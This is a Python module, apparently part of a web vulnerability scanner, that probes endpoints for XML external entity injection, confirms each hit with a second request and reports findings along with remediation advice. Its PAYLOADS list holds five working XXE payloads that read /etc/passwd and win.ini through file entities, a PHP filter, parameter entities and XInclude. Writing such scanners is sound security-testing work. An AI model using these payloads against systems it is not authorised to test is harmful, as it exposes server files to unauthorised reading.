import html as html_module

from ..models import Finding
from .common import send, snippet

CHECK = "XXE"

REMEDIATION = (
    "Disable external entity and DTD processing in the XML parser, reject documents that declare a DOCTYPE, "
    "and use a parser configured for the exact schema you expect."
)

PAYLOADS = [
    (
        '<?xml version="1.0" encoding="UTF-8"?><!DOCTYPE r [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><r>&xxe;</r>',
        ["root:x:0:0:"],
        "the Linux password file",
    ),
    (
        '<?xml version="1.0"?><!DOCTYPE r [<!ENTITY xxe SYSTEM "file:///c:/windows/win.ini">]><r>&xxe;</r>',
        ["[extensions]"],
        "the Windows win.ini file",
    ),
    (
        '<?xml version="1.0"?><!DOCTYPE r [<!ENTITY xxe SYSTEM "php://filter/convert.base64-encode/resource=/etc/passwd">]><r>&xxe;</r>',
        ["cm9vdDp4OjA6MD"],
        "the Linux password file through a PHP filter",
    ),
    (
        '<?xml version="1.0"?><!DOCTYPE r [<!ENTITY % p SYSTEM "file:///etc/passwd"> %p;]><r>ok</r>',
        ["root:x:0:0:"],
        "the Linux password file through a parameter entity",
    ),
    (
        '<?xml version="1.0"?><r xmlns:xi="http://www.w3.org/2001/XInclude"><xi:include href="file:///etc/passwd"/></r>',
        ["root:x:0:0:"],
        "the Linux password file through XInclude",
    ),
]


def run(point, session, context):
    context.count(CHECK, checks=1)
    baseline = context.baseline_body or ""
    for payload, markers, label in PAYLOADS:
        context.count(CHECK, payloads=1)
        if point.method == "POST":
            response, body, _, error = send(
                session, point, payload, headers={"Content-Type": "application/xml"}, body=payload
            )
        else:
            response, body, _, error = send(session, point, payload)
        if response is None or error:
            continue
        clean = html_module.unescape(body).replace(payload, "")
        matched = next((marker for marker in markers if marker in clean and marker not in baseline), "")
        if not matched:
            continue
        context.count(CHECK, payloads=1)
        if point.method == "POST":
            confirm, confirm_body, _, confirm_error = send(
                session, point, payload, headers={"Content-Type": "application/xml"}, body=payload
            )
        else:
            confirm, confirm_body, _, confirm_error = send(session, point, payload)
        if confirm is None or confirm_error or matched not in html_module.unescape(confirm_body).replace(payload, ""):
            continue
        return [
            Finding(
                check=CHECK,
                title="XML external entity injection",
                severity="High",
                url=point.url,
                method=point.method,
                parameter=point.param,
                description=(
                    f"The XML parser resolves external entities, and the document below returns the contents of {label}. "
                    "The same result comes back twice, so the entity is expanded on the server."
                ),
                payload=payload,
                evidence=f"entity output {matched} returned twice | response: {snippet(body, matched)}",
                remediation=REMEDIATION,
                confidence="high",
            )
        ]
    return []
